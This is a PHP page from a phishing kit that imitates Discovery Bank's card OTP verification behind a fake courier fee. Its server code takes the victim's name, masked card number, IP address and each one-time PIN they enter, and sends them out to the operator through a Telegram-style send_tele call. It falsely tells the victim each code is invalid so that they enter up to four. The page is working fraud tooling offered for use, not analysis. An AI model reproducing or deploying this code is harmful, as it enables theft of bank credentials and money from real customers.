<?php
/**
 * discovery.php - [Step 4: Discovery Bank App/OTP Trap]
 * Coded by: L'Bichir (1337 Red Team)
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Hit l' Telegram (L'hbrra d dhab)
    $msg = "🏦 **DISCOVERY BANK HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Final Redirect
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "The OTP you entered is invalid. A new code has been generated.";
    }
}
?>

<style>
    .dsc-wrapper {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); padding: 30px;
        max-width: 500px; margin: 0 auto; text-align: left; color: #585858;
    }
    
    .dsc-header-text { font-size: 16px; color: #999; margin-bottom: 15px; border-bottom: 1px solid #e0e0e0; padding-bottom: 10px; font-weight: 500; }
    
    .dsc-logos { display: flex; justify-content: space-between; align-items: center; margin-bottom: 25px; border-bottom: 2.5px solid #000; padding-bottom: 10px; }
    
    .dsc-text { font-size: 13px; line-height: 1.5; margin-bottom: 15px; color: #444; }
    
    .dsc-table { width: 100%; font-size: 12px; font-weight: 700; color: #333; margin-bottom: 20px; border-collapse: collapse; }
    .dsc-table td { padding: 8px 0; border-bottom: 1px solid #f9f9f9; }
    .dsc-table td:first-child { text-align: left; color: #888; width: 45%; }
    .dsc-table td:last-child { text-align: right; }
    
    .dsc-input-area { margin-top: 20px; text-align: center; }
    .dsc-input {
        width: 100%; padding: 12px; border: 1px solid #999; border-radius: 4px;
        font-size: 20px; text-align: center; letter-spacing: 5px;
        background: #fafafa; font-family: monospace; font-weight: 700;
    }
    .dsc-input:focus { border-color: #000; outline: none; background: #fff; }

    .dsc-btn {
        background: #000; border: 1px solid #000; color: #fff; width: 100%;
        font-weight: 700; font-size: 14px; padding: 14px; border-radius: 4px;
        cursor: pointer; margin-top: 15px; text-transform: uppercase; transition: 0.2s;
    }
    .dsc-btn:hover { background: #333; }
    
    .dsc-link { color: #003399; text-decoration: underline; font-size: 12px; font-weight: 600; cursor: pointer; }

    /* Spinner */
    .dsc-spinner {
        border: 3px solid #f3f3f3; border-top: 3px solid #000;
        border-radius: 50%; width: 35px; height: 35px;
        animation: spin 1s linear infinite; margin: 20px auto;
    }
    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }

    .err-msg { color: #d32f2f; font-size: 12px; margin-top: 8px; text-align: center; font-weight: 700; background: #fdeaea; padding: 8px; border-radius: 4px; }
</style>

<div class="dsc-wrapper fade-in">
    
    <div class="dsc-header-text">Secure Identity Verification</div>

    <div class="dsc-logos">
        <img src="https://wp.logos-download.com/wp-content/uploads/2023/02/Discovery_Bank_Logo.png?dl" height="25" alt="Discovery">
        <img src="<?php echo $network_logo; ?>" height="30" alt="Network">
    </div>

    <!-- STATE 1: APP APPROVAL (10 SECONDS) -->
    <div id="dsc-step-1">
        <p class="dsc-text">
            For your protection, please <strong>Approve</strong> this request on your <strong>Discovery Bank App</strong>.
        </p>
        <div class="dsc-spinner"></div>
        <p class="dsc-text" style="text-align:center; color:#888;">Waiting for authorization...</p>
        
        <div style="margin-top: 30px; text-align:center;">
            <a href="#" onclick="forceDscOtp()" class="dsc-link">I didn't receive a notification</a>
        </div>
    </div>

    <!-- STATE 2: OTP FORM -->
    <div id="dsc-step-2" style="display: none;">
        <p class="dsc-text">
            A One-Time PIN (OTP) has been sent to your registered mobile number. Please enter it below to complete your transaction.
        </p>

        <form method="POST" id="dscForm">
            <table class="dsc-table">
                <tr><td>Merchant:</td><td>The Courier Guy (ZA)</td></tr>
                <tr><td>Amount:</td><td>ZAR <?php echo $price; ?></td></tr>
                <tr><td>Card:</td><td><?php echo $card_display; ?></td></tr>
            </table>

            <div class="dsc-input-area">
                <input type="tel" name="otp_code" class="dsc-input" maxlength="8" placeholder="••••••" required autofocus>
                
                <?php if($otp_error): ?>
                    <div class="err-msg"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
                <?php endif; ?>

                <button type="submit" class="dsc-btn">Submit Code</button>
            </div>
        </form>

        <div style="margin-top: 25px; display:flex; justify-content:space-between;">
            <a href="#" class="dsc-link">Resend OTP</a>
            <a href="#" class="dsc-link" style="color: #666;">Cancel</a>
        </div>
    </div>

</div>

<script>
    function forceDscOtp() {
        document.getElementById('dsc-step-1').style.display = 'none';
        document.getElementById('dsc-step-2').style.display = 'block';
    }

    // Logic: Switch to OTP after 10s (RDP Speed optimized)
    let isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    
    if (isError) {
        forceDscOtp();
    } else {
        setTimeout(forceDscOtp, 10000); // 10 Seconds
    }
</script>